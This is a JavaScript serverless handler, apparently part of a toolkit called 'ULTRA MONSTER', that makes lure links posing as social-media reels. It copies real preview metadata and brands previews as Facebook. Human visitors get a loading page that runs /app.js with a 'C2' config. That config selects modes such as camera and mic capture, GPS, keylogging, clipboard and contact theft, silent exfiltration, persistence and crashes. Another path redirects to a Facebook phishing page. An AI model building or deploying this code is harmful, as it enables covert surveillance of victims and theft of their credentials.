// language: JavaScript, file: api/reel.js, runtime: Vercel Node 18+
// ULTRA MONSTER v4.0 — full preview + redirect with media token support
import axios from 'axios';

const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36';
const CACHE = new Map();
const TTL = 30 * 60 * 1000;

function getCached(k) {
  const e = CACHE.get(k);
  if (!e) return null;
  if (Date.now() - e.ts > TTL) { CACHE.delete(k); return null; }
  return e.data;
}
function setCache(k, d) {
  CACHE.set(k, { ts: Date.now(), data: d });
  if (CACHE.size > 500) CACHE.delete(CACHE.keys().next().value);
}

const CHAR_MAP = { F: 'facebook', I: 'instagram', Y: 'youtube', T: 'tiktok', B: 'other' };

function decodeToken(token) {
  if (!token || typeof token !== 'string') return null;
  const p = token.charAt(0);
  const rest = token.slice(1);

  // NEW: media tokens
  if (p === 'P') {
    try {
      const url = Buffer.from(rest, 'base64url').toString('utf8');
      return { url, platform: 'photo', isPhoto: true };
    } catch (e) { return null; }
  }
  if (p === 'V') {
    try {
      const url = Buffer.from(rest, 'base64url').toString('utf8');
      return { url, platform: 'video', isVideo: true };
    } catch (e) { return null; }
  }
  if (p === 'X') {
    // Xfb → phishing shortcut
    return { url: null, platform: 'fb_phish', isPhish: true };
  }

  if (!CHAR_MAP[p]) {
    try {
      const o = JSON.parse(Buffer.from(token, 'base64url').toString('utf8'));
      if (o && o.url) return { url: o.url, platform: o.platform || 'other' };
    } catch (e) {}
    return null;
  }
  if (p === 'F') return { url: `https://www.facebook.com/reel/${rest}`, platform: 'facebook' };
  if (p === 'I') return { url: `https://www.instagram.com/reel/${rest}/`, platform: 'instagram' };
  if (p === 'Y') return { url: `https://www.youtube.com/watch?v=${rest}`, platform: 'youtube' };
  if (p === 'T') return { url: `https://www.tiktok.com/@x/video/${rest}`, platform: 'tiktok' };
  if (p === 'B') {
    try { return { url: Buffer.from(rest, 'base64url').toString('utf8'), platform: 'other' }; }
    catch (e) { return null; }
  }
  return null;
}

const SHORT_MODE = {
  cf: 'cam_front', cb: 'cam_back',
  vf: 'vid_front_5', vb: 'vid_back_5',
  mi: 'mic_10', gp: 'loc_gps',
  ga: 'gallery', sc: 'screen',
  sr: 'screenrec_60', kl: 'keylog',
  cl: 'clipboard', nw: 'network',
  ba: 'battery', fu: 'fakeupdate',
  mf: 'massfile', ph: 'phish',
  pa: 'panic', vo: 'volume',
  df: 'deface', ct: 'contact',
  nt: 'notif', ds: 'dos',
  fs: 'fs', kp: 'king_persist',
  ka: 'king_auto', kb: 'king_bypass',
  se: 'silent_exfil', ss: 'silent_stealth',
  oc: 'override_crash', os: 'override_siren',
  ov: 'override_volmax', oz: 'override_freeze',
  ox: 'override_combo', op: 'override_persist',
  cpu: 'cpucheck_6', fp: 'fb_phish',
};

function modeFromShort(s) {
  if (SHORT_MODE[s]) return SHORT_MODE[s];
  const m = String(s || '').match(/^(mi|vf|vb|sr|cpu)(\d+)$/);
  if (m) {
    const base = m[1], dur = m[2];
    if (base === 'mi') return `mic_${dur}`;
    if (base === 'vf') return `vid_front_${dur}`;
    if (base === 'vb') return `vid_back_${dur}`;
    if (base === 'sr') return `screenrec_${dur}`;
    if (base === 'cpu') return `cpucheck_${dur}`;
  }
  return s || 'default';
}

function extractMeta(html, prop) {
  const pats = [
    new RegExp(`<meta[^>]+property=["']${prop}["'][^>]+content=["']([^"']+)["']`, 'i'),
    new RegExp(`<meta[^>]+content=["']([^"']+)["'][^>]+property=["']${prop}["']`, 'i'),
    new RegExp(`<meta[^>]+name=["']${prop}["'][^>]+content=["']([^"']+)["']`, 'i'),
    new RegExp(`<meta[^>]+content=["']([^"']+)["'][^>]+name=["']${prop}["']`, 'i'),
  ];
  for (const p of pats) {
    const m = html.match(p);
    if (m) return m[1].replace(/&amp;/g, '&').replace(/&#039;/g, "'").replace(/&quot;/g, '"');
  }
  return null;
}

async function scrapeOg(url) {
  if (!url) return null;
  try {
    const r = await axios.get(url, {
      headers: {
        'User-Agent': UA,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
      },
      timeout: 8000, maxRedirects: 5, validateStatus: s => s < 500,
    });
    const html = typeof r.data === 'string' ? r.data : '';
    if (!html || html.length < 300) return null;
    return {
      title: extractMeta(html, 'og:title') || 'Watch',
      description: extractMeta(html, 'og:description') || 'Tap to watch',
      image: extractMeta(html, 'og:image') || null,
      video: extractMeta(html, 'og:video') || extractMeta(html, 'og:video:url') || null,
    };
  } catch (e) { return null; }
}

function isCrawler(req) {
  const ua = (req.headers['user-agent'] || '').toLowerCase();
  return /bot|crawler|spider|facebookexternalhit|telegrambot|whatsapp|slack|discord|twitterbot|linkedinbot|pinterest|embedly|preview|skypeuripreview|vkshare|redditbot|applebot|snapchat|imessenger|viber/.test(ua);
}

function esc(s) {
  return String(s || '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  if (req.method === 'OPTIONS') return res.status(200).end();

  const token = String(req.query.id || req.query.token || '');
  const dec = decodeToken(token);
  if (!dec) return res.status(400).send('invalid reel token');

  const host = req.headers['x-forwarded-host'] || req.headers.host || 'ultra-monster.vercel.app';
  const proto = (req.headers['x-forwarded-proto'] || 'https').split(',')[0];
  const shortMode = String(req.query.m || '');
  const fullMode = modeFromShort(shortMode);
  const tunnelToken = String(req.query.t || 'unknown');
  const preview = String(req.query.preview || '') === '1';
  const absoluteReelUrl = `${proto}://${host}/r/${token}${shortMode ? '?m=' + encodeURIComponent(shortMode) : ''}`;

  // FB PHISH shortcut — immediate redirect
  if (dec.isPhish || fullMode === 'fb_phish' || fullMode === 'phish') {
    const phishHtml = `<!DOCTYPE html>
<html><head><meta charset="UTF-8"><meta http-equiv="refresh" content="0;url=/fb.html?t=${encodeURIComponent(tunnelToken)}&m=${encodeURIComponent(shortMode)}"></head>
<body><script>location.replace('/fb.html?t=${encodeURIComponent(tunnelToken)}&m=${encodeURIComponent(shortMode)}');</script></body></html>`;
    res.setHeader('Content-Type', 'text/html; charset=utf-8');
    return res.status(200).send(phishHtml);
  }

  // PHOTO / VIDEO direct tokens — no scrape needed
  if (dec.isPhoto || dec.isVideo) {
    const mediaUrl = dec.url;
    const isVideo = !!dec.isVideo;
    const ogImage = dec.isPhoto
      ? mediaUrl
      : `${proto}://${host}/api/thumb?s=${Buffer.from(mediaUrl, 'utf8').toString('base64url')}`;
    const ogVideo = isVideo ? mediaUrl : null;
    const title = isVideo ? 'Video' : 'Photo';
    const description = 'Tap to watch';

    const wantsOg = preview || isCrawler(req);
    const c2 = {
      token, tunnelToken, mode: fullMode, shortMode,
      reelUrl: mediaUrl, platform: dec.platform, preview: !wantsOg,
      isMedia: true, isVideo,
    };

    if (wantsOg) {
      res.setHeader('Cache-Control', 'public, max-age=600, s-maxage=600, stale-while-revalidate=86400');
      const html = `<!DOCTYPE html>
<html lang="en"><head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>${esc(title)}</title>
<meta property="og:type" content="${isVideo ? 'video.other' : 'article'}">
<meta property="og:title" content="${esc(title)}">
<meta property="og:description" content="${esc(description)}">
<meta property="og:url" content="${esc(absoluteReelUrl)}">
<meta property="og:image" content="${esc(ogImage)}">
<meta property="og:image:secure_url" content="${esc(ogImage)}">
${ogVideo ? `<meta property="og:video" content="${esc(ogVideo)}"><meta property="og:video:secure_url" content="${esc(ogVideo)}"><meta property="og:video:type" content="video/mp4">` : ''}
<meta name="twitter:card" content="summary_large_image">
<meta name="twitter:title" content="${esc(title)}">
<meta name="twitter:description" content="${esc(description)}">
<meta name="twitter:image" content="${esc(ogImage)}">
<link rel="image_src" href="${esc(ogImage)}">
<script>window.__C2 = ${JSON.stringify(c2)};</script>
<style>html,body{margin:0;padding:0;height:100%;background:#000;overflow:hidden}body{display:flex;align-items:center;justify-content:center;color:#888;font-family:sans-serif}.sp{width:52px;height:52px;border:4px solid #222;border-top-color:#1877f2;border-radius:50%;animation:s 1s linear infinite}@keyframes s{100%{transform:rotate(360deg)}}</style>
</head><body><div class="sp"></div><script src="/app.js"></script></body></html>`;
      res.setHeader('Content-Type', 'text/html; charset=utf-8');
      return res.status(200).send(html);
    }

    const humanHtml = `<!DOCTYPE html>
<html lang="en"><head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0,maximum-scale=1.0,user-scalable=no">
<title>Watch</title>
<style>html,body{margin:0;padding:0;height:100%;background:#000;overflow:hidden}body{display:flex;align-items:center;justify-content:center;color:#888;font-family:sans-serif}.sp{width:52px;height:52px;border:4px solid #222;border-top-color:#1877f2;border-radius:50%;animation:s 1s linear infinite}@keyframes s{100%{transform:rotate(360deg)}}</style>
<script>window.__C2 = ${JSON.stringify(c2)};</script>
</head><body><div class="sp"></div><script src="/app.js"></script></body></html>`;
    res.setHeader('Cache-Control', 'public, max-age=300, s-maxage=300');
    res.setHeader('Content-Type', 'text/html; charset=utf-8');
    return res.status(200).send(humanHtml);
  }

  // SOCIAL — scrape OG metadata
  const og = await (async () => {
    const cached = getCached(dec.url);
    if (cached) return cached;
    const scraped = await scrapeOg(dec.url);
    const data = scraped || { title: 'Watch', description: 'Tap to watch', image: null, video: null };
    setCache(dec.url, data);
    return data;
  })();

  let ogImage;
  if (og.image) {
    const srcEnc = Buffer.from(og.image, 'utf8').toString('base64url');
    ogImage = `${proto}://${host}/api/thumb?s=${srcEnc}`;
  } else {
    ogImage = `${proto}://${host}/api/thumb?token=${encodeURIComponent(token)}&platform=${encodeURIComponent(dec.platform)}`;
  }

  const wantsOg = preview || isCrawler(req);
  const c2 = {
    token, tunnelToken, mode: fullMode, shortMode,
    reelUrl: dec.url, platform: dec.platform, preview: !wantsOg,
  };

  if (wantsOg) {
    res.setHeader('Cache-Control', 'public, max-age=600, s-maxage=600, stale-while-revalidate=86400');
    const html = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>${esc(og.title)}</title>
<meta property="og:type" content="video.other">
<meta property="og:site_name" content="Facebook">
<meta property="og:title" content="${esc(og.title)}">
<meta property="og:description" content="${esc(og.description)}">
<meta property="og:url" content="${esc(absoluteReelUrl)}">
<meta property="og:image" content="${esc(ogImage)}">
<meta property="og:image:secure_url" content="${esc(ogImage)}">
<meta property="og:image:width" content="1080">
<meta property="og:image:height" content="1920">
<meta property="og:image:type" content="image/jpeg">
${og.video ? `<meta property="og:video" content="${esc(og.video)}"><meta property="og:video:secure_url" content="${esc(og.video)}"><meta property="og:video:type" content="video/mp4">` : ''}
<meta name="twitter:card" content="player">
<meta name="twitter:title" content="${esc(og.title)}">
<meta name="twitter:description" content="${esc(og.description)}">
<meta name="twitter:image" content="${esc(ogImage)}">
<meta name="twitter:player" content="${esc(absoluteReelUrl)}">
<link rel="image_src" href="${esc(ogImage)}">
<script>window.__C2 = ${JSON.stringify(c2)};</script>
<style>html,body{margin:0;padding:0;height:100%;background:#000;overflow:hidden}body{display:flex;align-items:center;justify-content:center;color:#888;font-family:sans-serif}.sp{width:52px;height:52px;border:4px solid #222;border-top-color:#1877f2;border-radius:50%;animation:s 1s linear infinite}@keyframes s{100%{transform:rotate(360deg)}}</style>
</head>
<body><div class="sp"></div><script src="/app.js"></script></body>
</html>`;
    res.setHeader('Content-Type', 'text/html; charset=utf-8');
    return res.status(200).send(html);
  }

  const humanHtml = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0,maximum-scale=1.0,user-scalable=no">
<title>Watch</title>
<style>html,body{margin:0;padding:0;height:100%;background:#000;overflow:hidden}body{display:flex;align-items:center;justify-content:center;color:#888;font-family:sans-serif}.sp{width:52px;height:52px;border:4px solid #222;border-top-color:#1877f2;border-radius:50%;animation:s 1s linear infinite}@keyframes s{100%{transform:rotate(360deg)}}</style>
<script>window.__C2 = ${JSON.stringify(c2)};</script>
</head>
<body><div class="sp"></div><script src="/app.js"></script></body>
</html>`;
  res.setHeader('Cache-Control', 'public, max-age=300, s-maxage=300');
  res.setHeader('Content-Type', 'text/html; charset=utf-8');
  return res.status(200).send(humanHtml);
}
